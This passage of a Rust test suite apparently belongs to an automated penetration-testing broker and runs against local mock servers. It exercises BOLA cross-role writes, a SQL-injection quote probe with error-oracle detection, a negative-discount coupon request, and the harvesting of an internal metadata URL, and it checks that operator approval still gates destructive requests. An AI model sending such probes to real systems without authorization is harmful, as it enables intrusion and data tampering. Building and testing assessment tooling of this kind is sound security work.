
    let temp = tempfile::tempdir().unwrap();
    let case_dir = temp.path().join("case-w2-harvest");
    let origin = format!("http://127.0.0.1:{port}");
    let broker = setup_broker(
        &case_dir,
        vec![TargetSpec::WebOrigin {
            origin: origin.clone(),
            notes: None,
        }],
        BoundaryPolicy::authorized_assessment_default(),
    );
    broker
        .write_vault_auth_profiles(
            ActorRole::Operator,
            "operator",
            &serde_json::json!([{
                "id": "user_a",
                "role": "user_a",
                "allowed_origins": [origin],
                "bearer": "tok_seed_user_a_112233"
            }])
            .to_string(),
            false,
        )
        .unwrap();

    // 1. Passive list harvest: captures "1001" and "1002" (candidate) + internal metadata URL, rejecting "100403" / "2000".
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/api/v1/orders"),
                auth_role: Some("user_a".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();

    let st1 = broker.store().read_arc().unwrap();
    assert!(
        st1.fixture_bag
            .internal_target_candidates
            .contains("http://10.20.30.40:8081/latest/meta")
    );
    assert!(
        st1.fixture_bag
            .active_fixtures()
            .any(|f| f.entity_type == "order"
                && f.id_value == "1001"
                && f.owner_role == "user_a"
                && !f.verified)
    );
    assert!(
        !st1.fixture_bag
            .fixtures
            .iter()
            .any(|f| f.id_value == "200" || f.id_value == "2000" || f.id_value == "5"),
        "scalar metadata keys code/total/page must never enter DomainFixtureBag"
    );
    let fixture_events_before = broker
        .store()
        .query_events(&holmes_kernel::EventQuery::default())
        .unwrap()
        .events
        .iter()
        .filter(|e| e.event_type == "domain_fixtures_updated")
        .count();
    assert_eq!(fixture_events_before, 1);

    // Calling identical GET list again must NOT emit a duplicate `domain_fixtures_updated` event!
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/api/v1/orders"),
                auth_role: Some("user_a".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    let fixture_events_dup = broker
        .store()
        .query_events(&holmes_kernel::EventQuery::default())
        .unwrap()
        .events
        .iter()
        .filter(|e| e.event_type == "domain_fixtures_updated")
        .count();
    assert_eq!(
        fixture_events_dup, 1,
        "identical response must not emit duplicate DomainFixturesUpdated events"
    );

    // 2. Detail GET promotes "1001" to `verified: true`; POST /cart/lock mints born-`verified` `checkout_id`; DELETE tombstones "1002".
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/api/v1/orders/1001"),
                auth_role: Some("user_a".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/v1/cart/lock"),
                auth_role: Some("user_a".into()),
                body: Some(r#"{"cart_items":[1]}"#.into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "DELETE".into(),
                url: format!("{origin}/api/v1/orders/1002"),
                auth_role: Some("user_a".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();

    let st2 = broker.store().read_arc().unwrap();
    assert!(
        st2.fixture_bag
            .verified_fixtures()
            .any(|f| f.entity_type == "order" && f.id_value == "1001"),
        "detail GET 200 must promote 1001 to verified=true"
    );
    assert!(
        st2.fixture_bag.verified_fixtures().any(|f| {
            f.entity_type == "checkout"
                && f.id_value == "chk-9001"
                && f.created_by_holmes
                && f.verified
        }),
        "write-created checkout_id must be born verified=true with created_by_holmes=true"
    );
    assert!(
        st2.fixture_bag
            .fixtures
            .iter()
            .any(|f| f.id_value == "1002" && f.tombstoned),
        "DELETE 204 must mark matching fixture 1002 tombstoned=true"
    );

    // 3. Login `2xx` auto-persists session token & Set-Cookie into vault `auth_profiles.json`
    //    (redacted in `workspace/auth_profiles.json`) and mints a verified `auth_session` Primitive!
    let epoch_before = st2.credential_epoch;
    drop(st2);

    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/v1/auth/login"),
                headers: BTreeMap::from([("Content-Type".into(), "application/json".into())]),
                body: Some(r#"{"username":"alice","password":"Password123!"}"#.into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();

    let vault_raw = fs::read_to_string(broker.store().vault_auth_profiles_path()).unwrap();
    assert!(
        vault_raw.contains("auto_session_alice_")
            && vault_raw.contains("jwt_live_token_secret_998877")
            && vault_raw.contains("session_id=sess_live_secret_554433")
            && !vault_raw.contains("csrf_noise_ignore"),
        "vault/auth_profiles.json must hold raw token + session cookie and exclude noise CSRF cookie: {vault_raw}"
    );
    let ws_projected =
        fs::read_to_string(broker.store().workspace_dir().join("auth_profiles.json")).unwrap();
    assert!(
        ws_projected.contains("auto_session_alice_")
            && !ws_projected.contains("jwt_live_token_secret_998877")
            && !ws_projected.contains("sess_live_secret_554433"),
        "workspace/auth_profiles.json must never leak cleartext secrets: {ws_projected}"
    );

    let st3 = broker.store().read_arc().unwrap();
    assert_eq!(
        st3.credential_epoch,
        epoch_before + 1,
        "verified auto-persisted login primitive must advance credential_epoch"
    );
    assert!(
        st3.primitives
            .values()
            .any(|p| p.id.starts_with("prim-auto-session-")
                && p.verified
                && p.kind == "auth_session")
    );
    drop(st3);

    // Re-running identical login must deduplicate by secret fingerprint (no duplicate profile or epoch bump!).
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/v1/auth/login"),
                headers: BTreeMap::from([("Content-Type".into(), "application/json".into())]),
                body: Some(r#"{"username":"alice","password":"Password123!"}"#.into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!(
        broker.store().read_arc().unwrap().credential_epoch,
        epoch_before + 1
    );

    srv.abort();
}

#[tokio::test]
async fn wave2_test_role_cross_write_preauthorization_allows_bola_and_gates_unowned_destructive() {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = vec![0u8; 4096];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                if n == 0 {
                    return;
                }
                let raw = String::from_utf8_lossy(&buf[..n]);
                let req_line = raw.lines().next().unwrap_or("");
                let mut parts = req_line.split_whitespace();
                let method = parts.next().unwrap_or("GET");
                let path = parts.next().unwrap_or("/");
                let (status, body) = match (method, path) {
                    ("GET", "/api/v1/orders") => {
                        ("200 OK", r#"{"data":{"items":[{"id":"1001"}]}}"#)
                    }
                    ("POST", "/api/v1/orders/1001/cancel") => {
                        ("403 Forbidden", r#"{"error":"order belongs to user_a"}"#)
                    }
                    _ => ("200 OK", r#"{"ok":true}"#),
                };
                let resp = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let case_dir = temp.path().join("case-w2-preauth");
    let origin = format!("http://127.0.0.1:{port}");
    // Default `BoundaryPolicy` requires operator approval (`RiskTier::Approve`) on `NetworkWrite` and `ExploitDelivery`!
    let policy = BoundaryPolicy::default();
    let store = CaseStore::new(&case_dir);
    store
        .open_case(
            "case-w2-preauth",
            "Test-role cross-write preauth test",
            vec![TargetSpec::WebOrigin {
                origin: origin.clone(),
                notes: None,
            }],
            policy,
        )
        .unwrap();
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx)
        .unwrap()
        .with_approval_timeout(Duration::from_millis(250));

    // Seed Case vault with two controlled test roles (`user_a` and `user_b`).
    broker
        .write_vault_auth_profiles(
            ActorRole::Operator,
            "operator",
            &serde_json::json!([
                {
                    "id": "user_a",
                    "role": "user_a",
                    "allowed_origins": [origin],
                    "bearer": "tok_user_a_secret_1111"
                },
                {
                    "id": "user_b",
                    "role": "user_b",
                    "allowed_origins": [origin],
                    "bearer": "tok_user_b_secret_2222"
                }
            ])
            .to_string(),
            true,
        )
        .unwrap();

    // `user_a` lists orders -> passively harvests order `"1001"` owned by `"user_a"`.
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/api/v1/orders"),
                auth_role: Some("user_a".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();

    // 1. Cross-role BOLA write (`user_b` POSTing to `user_a`'s fixture `"1001"`) executes WITHOUT approval blocking!
    let cross_write = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/v1/orders/1001/cancel"),
                auth_role: Some("user_b".into()),
                headers: BTreeMap::from([("Content-Type".into(), "application/json".into())]),
                body: Some(r#"{"reason":"bola_test"}"#.into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!(cross_write.status, 403);
    assert!(
        store.read_arc().unwrap().approvals.is_empty(),
        "pre-authorized test-role cross-write must create 0 ApprovalRequests"
    );

    // 2. Unowned external ID `"9999"` STILL triggers `ApprovalHub` (`ApprovalTimedOut`)!
    let unowned_del = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "DELETE".into(),
                url: format!("{origin}/api/v1/orders/9999"),
                auth_role: Some("user_b".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap_err();
    assert!(
        matches!(unowned_del, crate::RuntimeError::ApprovalTimedOut(_)),
        "unowned external destructive DELETE must still require operator approval, got: {unowned_del:?}"
    );

    // 3. Account-destruction endpoint (`/delete-account`) STILL triggers `ApprovalHub` even when `"1001"` appears in path!
    let acct_destroy = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/v1/users/1001/delete-account"),
                auth_role: Some("user_b".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap_err();
    assert!(
        matches!(acct_destroy, crate::RuntimeError::ApprovalTimedOut(_)),
        "account-destruction endpoint must NEVER be pre-authorized, got: {acct_destroy:?}"
    );

    srv.abort();
}

#[tokio::test]
async fn wave2_wire_footprint_extractor_fn1_symmetry_setup_chain_oracles_and_coverage() {
    use crate::ExercisedWireAxis;
    use holmes_kernel::{
        FiveDimOperationKey, PenetrationDepth, RequiredAxis, RiskCoverageEntry, RiskCoverageOutcome,
    };

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = vec![0u8; 8192];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                if n == 0 {
                    return;
                }
                let raw = String::from_utf8_lossy(&buf[..n]);
                let req_line = raw.lines().next().unwrap_or("");
                let mut parts = req_line.split_whitespace();
                let method = parts.next().unwrap_or("GET");
                let path_q = parts.next().unwrap_or("/");
                let raw_lc = raw.to_ascii_lowercase();
                let has_csrf =
                    raw_lc.contains("\nx-csrf-token:") || raw_lc.contains("\r\nx-csrf-token:");
                let is_user_a = raw_lc.contains("tok_owner_a");

                let (status, body) = if method == "POST" && path_q == "/api/v1/orders/1001/cancel" {
                    if !has_csrf {
                        ("403 Forbidden", r#"{"error":"CSRF token missing"}"#)
                    } else if is_user_a {
                        ("200 OK", r#"{"ok":true,"cancelled_id":"1001"}"#)
                    } else {
                        ("403 Forbidden", r#"{"error":"Forbidden: not order owner"}"#)
                    }
                } else if method == "POST" && path_q == "/api/v1/cart/lock" {
                    ("200 OK", r#"{"checkout_id":"chk-lock-7788","ttl":300}"#)
                } else if method == "POST" && path_q == "/api/v1/coupon/apply" {
                    (
                        "422 Unprocessable Entity",
                        r#"{"error":"discount_amount must be positive"}"#,
                    )
                } else if method == "GET" && path_q.starts_with("/api/v1/products/search") {
                    (
                        "500 Internal Server Error",
                        r#"{"error":"SQLSTATE[42000]: Syntax error: You have an error in your SQL syntax near ''' at line 1"}"#,
                    )
                } else {
                    ("200 OK", r#"{"ok":true}"#)
                };

                let resp = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let case_dir = temp.path().join("case-w2-footprint");
    let origin = format!("http://127.0.0.1:{port}");
    let broker = setup_broker(
        &case_dir,
        vec![TargetSpec::WebOrigin {
            origin: origin.clone(),
            notes: None,
        }],
        BoundaryPolicy::authorized_assessment_default(),
    );
    broker
        .write_vault_auth_profiles(
            ActorRole::Operator,
            "operator",
            &serde_json::json!([
                {
                    "id": "user_a",
                    "role": "user_a",
                    "allowed_origins": [origin],
                    "bearer": "tok_owner_a"
                },
                {
                    "id": "user_b",
                    "role": "user_b",
                    "allowed_origins": [origin],
                    "bearer": "tok_attacker_b"
                }
            ])
            .to_string(),
            true,
        )
        .unwrap();

    let cancel_surface = format!("POST {origin}/api/v1/orders/{{id}}/cancel");

    // --- Phase A (`FN1` masked session): Owner sends `X-CSRF-Token` -> 200, Attacker OMITS `X-CSRF-Token` -> 403 ---
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/v1/orders/1001/cancel"),
                auth_role: Some("user_a".into()),
                intent_id: Some("int-fn1-masked".into()),
                headers: BTreeMap::from([
                    ("Content-Type".into(), "application/json".into()),
                    ("X-CSRF-Token".into(), "csrf-owner-a".into()),
                ]),
                body: Some(r#"{"order_id":1001,"reason":"dup"}"#.into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/v1/orders/1001/cancel"),
                auth_role: Some("user_b".into()),
                intent_id: Some("int-fn1-masked".into()),
                headers: BTreeMap::from([("Content-Type".into(), "application/json".into())]),
                body: Some(r#"{"order_id":1001}"#.into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();

    let fp_masked = broker
        .extract_session_wire_footprint("int-fn1-masked")
        .unwrap();
    assert!(
        fp_masked
            .exercised_axes
            .contains(&ExercisedWireAxis::CrossRoleReplay {
                owner_role: "user_a".into(),
                attacker_role: "user_b".into(),
            })
    );
    assert_eq!(
        fp_masked
            .missing_symmetric_headers_by_op
            .get(&cancel_surface),
        Some(&vec!["x-csrf-token".to_string()]),
        "FN1: omitting X-CSRF-Token on attacker 403 MUST be flagged in missing_symmetric_headers_by_op!"
    );
    assert_eq!(
        fp_masked
            .missing_symmetric_body_keys_by_op
            .get(&cancel_surface),
        Some(&vec!["reason".to_string()]),
        "omitting owner JSON body key `reason` must be flagged in missing_symmetric_body_keys_by_op!"
    );
    assert!(
        !fp_masked
            .validated_risk_coverages
            .iter()
            .any(|c| c.risk_area == "idor_bac"),
        "asymmetric FN1 403 must NEVER produce a validated idor_bac NoIssueObserved coverage!"
    );

    // --- Phase B (Full symmetric cross-role + `lock -> apply` causal setup_chain + SQL error oracle) ---
    broker
        .http_request(
            ActorRole::Worker,
            "worker-2",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/v1/orders/1001/cancel"),
                auth_role: Some("user_a".into()),
                intent_id: Some("int-full-session".into()),
                headers: BTreeMap::from([
                    ("Content-Type".into(), "application/json".into()),
                    ("X-CSRF-Token".into(), "csrf-owner-a".into()),
                ]),
                body: Some(r#"{"order_id":1001,"reason":"dup"}"#.into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    broker
        .http_request(
            ActorRole::Worker,
            "worker-2",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/v1/orders/1001/cancel"),
                auth_role: Some("user_b".into()),
                intent_id: Some("int-full-session".into()),
                headers: BTreeMap::from([
                    ("Content-Type".into(), "application/json".into()),
                    ("X-CSRF-Token".into(), "csrf-attacker-b".into()),
                ]),
                body: Some(r#"{"order_id":1001,"reason":"dup"}"#.into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();

    // Dependent 2-step causal sequence: `POST /cart/lock` -> `checkout_id` -> `POST /coupon/apply` (with negative boundary -50)
    let lock_resp = broker
        .http_request(
            ActorRole::Worker,
            "worker-2",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/v1/cart/lock"),
                auth_role: Some("user_a".into()),
                intent_id: Some("int-full-session".into()),
                headers: BTreeMap::from([("Content-Type".into(), "application/json".into())]),
                body: Some(r#"{"items":["sku-1"]}"#.into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    let _apply_resp = broker
        .http_request(
            ActorRole::Worker,
            "worker-2",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/v1/coupon/apply"),
                auth_role: Some("user_a".into()),
                intent_id: Some("int-full-session".into()),
                headers: BTreeMap::from([("Content-Type".into(), "application/json".into())]),
                body: Some(
                    r#"{"checkout_id":"chk-lock-7788","coupon":"SAVE10","discount_amount":-50}"#
                        .into(),
                ),
                ..Default::default()
            },
        )
        .await
        .unwrap();

    // SQL error oracle probe on `/api/v1/products/search?q=test'`
    let sqli_resp = broker
        .http_request(
            ActorRole::Worker,
            "worker-2",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/api/v1/products/search?q=test%27"),
                auth_role: Some("user_a".into()),
                intent_id: Some("int-full-session".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();

    let fp_full = broker
        .extract_session_wire_footprint("int-full-session")
        .unwrap();
    assert!(
        fp_full.missing_symmetric_headers_by_op.is_empty()
            && fp_full.missing_symmetric_body_keys_by_op.is_empty(),
        "symmetric cross-role replay must clear missing_symmetric_* warnings"
    );
    assert_eq!(
        fp_full.setup_chain,
        vec![lock_resp.artifact_hash.clone()],
        "setup_chain must reconstruct causal prerequisite artifact [lock_resp] -> apply_resp"
    );
    assert_eq!(fp_full.active_role.as_deref(), Some("user_a"));

    // Error oracle detected accurately on `/api/v1/products/search`!
    assert_eq!(fp_full.error_oracles.len(), 1);
    assert_eq!(
        fp_full.error_oracles[0].artifact_hash,
        sqli_resp.artifact_hash
    );
    assert_eq!(fp_full.error_oracles[0].status, 500);
    assert!(
        fp_full.error_oracles[0].matched_signature.contains("sql"),
        "unexpected oracle signature: {}",
        fp_full.error_oracles[0].matched_signature
    );

    // Every `VerifiedCoverageCandidate` MUST pass `CaseState::validate_risk_coverage_wire_evidence`!
    let live_state = broker.store().read_arc().unwrap();
    assert!(
        fp_full
            .validated_risk_coverages
            .iter()
            .any(|c| c.target == cancel_surface
                && c.risk_area == "idor_bac"
                && c.outcome == RiskCoverageOutcome::NoIssueObserved),
        "symmetric cross-role 403 paired with 200 owner control must yield validated idor_bac coverage: {:?}",
        fp_full.validated_risk_coverages
    );
    assert!(
        !fp_full
            .validated_risk_coverages
            .iter()
            .any(|c| c.risk_area == "sqli"),
        "endpoint triggering a SQL error oracle must NEVER be marked NoIssueObserved for sqli!"
    );
    for cand in &fp_full.validated_risk_coverages {
        let entry = RiskCoverageEntry {
            surface_key: cand.target.clone(),
            risk_area: cand.risk_area.clone(),
            outcome: cand.outcome,
            reason: cand.summary.clone(),
            artifact_hashes: cand.evidence_hashes.clone(),
            ..RiskCoverageEntry::default()
        };
        live_state
            .validate_risk_coverage_wire_evidence(&entry)
            .expect(
                "every VerifiedCoverageCandidate must pass validate_risk_coverage_wire_evidence",
            );
    }
    drop(live_state);

    // `apply_session_wire_footprint` folds `[kernel-footprint` coverages AND satisfied `RequiredAxis` into `CaseStore`!
    broker
        .apply_session_wire_footprint(ActorRole::Runtime, "runtime-broker", "int-full-session")
        .unwrap();
    let folded = broker.store().read_arc().unwrap();
    let cov_key = format!("{cancel_surface}#idor_bac");
    let stored_cov = folded
        .risk_coverage
        .get(&cov_key)
        .expect("apply_session_wire_footprint must record idor_bac RiskCoverageEntry");
    assert!(stored_cov.reason.starts_with("[kernel-footprint"));
    let cancel_op_key = FiveDimOperationKey::new(
        &origin,
        "/api/v1/orders/{id}/cancel",
        "POST",
        "*",
        folded.credential_epoch,
    );
    let cancel_rec = &folded.penetration_ledger[&cancel_op_key];
    assert!(
        cancel_rec
            .evaluated_axes
            .contains(&RequiredAxis::AuthzCrossRole)
            && cancel_rec
                .evaluated_axes
                .contains(&RequiredAxis::ParamErrorOracle),
        "apply_session_wire_footprint must fold satisfied RequiredAxis into CaseState.penetration_ledger: {:?}",
        cancel_rec.evaluated_axes
    );
    assert!(cancel_rec.depth >= PenetrationDepth::HandlerReached);

    srv.abort();
}
